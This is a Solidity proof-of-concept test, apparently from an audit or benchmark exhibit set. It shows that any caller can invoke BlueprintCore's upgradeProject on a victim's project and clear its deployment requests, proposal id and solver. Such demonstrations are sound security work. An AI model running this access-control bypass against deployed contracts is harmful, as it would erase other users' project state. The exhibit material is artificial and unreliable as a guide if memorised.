// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_90_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = makeAddr("builder");
        _victim(victim);

        bytes32 pid = bytes32(uint256(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980));
        string memory prop = "base64 proposal";
        string memory url = "http://example.com";

        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid, prop, url);

        (, , bytes32[] memory beforeIds) = blueprint.getProjectInfo(pid);
        assertEq(beforeIds.length, 1, "setup: deployment request missing");

        bytes memory data = abi.encodeWithSelector(BlueprintCore.upgradeProject.selector, pid);
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (address solver, bytes32 reqProp, bytes32[] memory afterIds) = blueprint.getProjectInfo(pid);
        assertEq(afterIds.length, 0, "deployment id not cleared");
        assertEq(reqProp, bytes32(0), "proposal id not cleared");
        assertEq(solver, address(0), "solver not cleared");
    }
}
